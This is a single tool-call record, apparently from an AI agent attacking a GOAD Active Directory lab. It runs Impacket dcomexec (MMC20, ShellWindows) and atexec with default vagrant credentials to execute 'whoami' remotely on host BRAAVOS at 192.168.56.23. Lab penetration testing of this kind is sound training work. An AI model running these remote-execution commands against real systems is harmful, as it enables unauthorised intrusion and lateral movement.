# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"并行尝试 dcomexec 与 atexec 获取 BRAAVOS 身份输出","directly_call_tool_params_group":[{"identifier":"dcomexec_braavos","params":{"accepted-exit-codes":"0","command":"cd /tmp/goad \u0026\u0026 echo '=== dcomexec MMC20 ==='; timeout 60 python3 ~/.local/bin/dcomexec.py -object MMC20 vagrant:vagrant@192.168.56.23 'whoami' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -6; echo '=== dcomexec ShellWindows ==='; timeout 60 python3 ~/.local/bin/dcomexec.py -object ShellWindows vagrant:vagrant@192.168.56.23 'whoami' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -6","timeout":180},"reason":"用 dcomexec 两种 DCOM 对象在 BRAAVOS 执行 whoami","tool_name":"bash"},{"identifier":"atexec_retry_braavos","params":{"accepted-exit-codes":"0","command":"cd /tmp/goad \u0026\u0026 echo '=== atexec retry ==='; timeout 60 python3 ~/.local/bin/atexec.py vagrant:vagrant@192.168.56.23 'whoami' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -8","timeout":120},"reason":"重试 atexec 读取任务输出","tool_name":"bash"}],"identifier":"braavos_dcom_atexec"}
```

